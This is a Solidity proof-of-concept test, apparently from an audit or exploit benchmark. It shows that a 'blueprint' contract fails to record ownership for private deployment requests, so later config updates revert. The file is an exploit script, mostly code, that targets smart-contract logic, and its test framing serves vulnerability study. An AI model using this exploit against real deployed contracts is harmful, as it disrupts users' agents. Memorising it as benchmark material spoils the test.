// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L02_r1 is ExhibitHarness {
    address internal attacker = address(0xA77AC4);
    address internal legit = address(0xB0B);
    address internal worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function _createAgentFor(address user, bytes32 pid) internal returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createAgentWithToken(pid, "proposal", worker, "server", address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _victim(legit);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        // Probe BEFORE: legit user creates an agent (ownership recorded) and updates config.
        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _createAgentFor(legit, pid1);
        bytes memory data1 = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken), pid1, req1, "cfg1"
        );
        vm.prank(legit);
        bool okBefore = _probe("updateConfig", address(blueprint), data1);
        assertTrue(okBefore, "legit update should succeed before attack");

        // ATTACK: attacker creates a private deployment request (ownership not recorded).
        bytes32 pid2 = bytes32(uint256(2));
        vm.prank(attacker);
        bytes32 req2 = blueprint.createProjectIDAndPrivateDeploymentRequest(pid2, "proposal", worker, "server");

        // Probe AFTER: attacker (creator) attempts to update the fresh request; must revert.
        bytes memory data2 = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken), pid2, req2, "cfg2"
        );
        vm.prank(attacker);
        bool okAfter = _probe("updateConfig", address(blueprint), data2);
        assertFalse(okAfter, "vulnerability absent: update succeeded");
    }
}
